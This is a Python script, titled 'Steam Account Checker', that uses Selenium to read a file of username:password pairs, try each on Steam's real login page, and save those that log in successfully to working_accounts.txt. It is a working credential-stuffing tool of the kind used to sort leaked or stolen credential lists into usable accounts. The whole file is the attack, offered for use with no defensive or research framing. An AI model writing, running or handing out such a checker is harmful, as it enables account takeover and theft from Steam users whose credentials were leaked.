#!/usr/bin/env python3

import os
import time
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.common.exceptions import NoSuchElementException, TimeoutException

def clear_console():
    """Clears the console screen."""
    os.system('cls' if os.name == 'nt' else 'clear')

def check_account(username, password):
    """Checks a single Steam account."""
    try:
        # TODO: Add correct webdriver path and options
        driver = webdriver.Chrome()
        driver.get("https://store.steampowered.com/login/")

        username_field = driver.find_element(By.ID, "input_username")
        password_field = driver.find_element(By.ID, "input_password")
        login_button = driver.find_element(By.CSS_SELECTOR, "button[data-testid='global-header-login-btn']")

        username_field.send_keys(username)
        password_field.send_keys(password)
        login_button.click()

        # Wait for either a successful login or an error message
        WebDriverWait(driver, 10).until(
            EC.any_of(
                EC.presence_of_element_located((By.ID, "account_pulldown")),  # Successful login
                EC.presence_of_element_located((By.CLASS_NAME, "error"))  # Error message
            )
        )

        if driver.find_elements(By.ID, "account_pulldown"):
            return True
        else:
            return False

    except (NoSuchElementException, TimeoutException) as e:
        print(f"A component of the login page was not found. This could be due to a change in the Steam login page or a network issue. Account {username} could not be checked.")
        return False
    except Exception as e:
        print(f"An unexpected error occurred while checking {username}: {e}")
        return False
    finally:
        if 'driver' in locals():
            driver.quit()

def main():
    """Main function to run the Steam checker."""
    clear_console()
    print("============================================================")
    print("Steam Account Checker")
    print("============================================================")
    print("\nIMPORTANT NOTE:")
    print("This script uses Selenium to automate the login process. You will need to have a version of ChromeDriver installed that is compatible with your version of Chrome. For more information, please see the Selenium documentation.")
    print("This script does not handle Steam Guard (2-factor authentication). Accounts with Steam Guard enabled will be marked as invalid.")
    print("------------------------------------------------------------\n")

    while True:
        account_file = input("Enter the path to your account list file (e.g., /sdcard/Download/accounts.txt): ")
        if os.path.exists(account_file):
            break
        else:
            print("File not found. Please enter a valid path.")

    with open(account_file, 'r') as f:
        accounts = [line.strip() for line in f]

    print(f"Found {len(accounts)} accounts. Starting checker...")

    valid_accounts = []

    for account in accounts:
        username, password = account.split(':')
        if check_account(username, password):
            print(f"Account {username} is valid.")
            valid_accounts.append(account)
        else:
            print(f"Account {username} is invalid.")

    with open("working_accounts.txt", "w") as f:
        for account in valid_accounts:
            f.write(account + "\n")

    print(f"\nFound {len(valid_accounts)} valid accounts. Saved to working_accounts.txt")

if __name__ == "__main__":
    main()
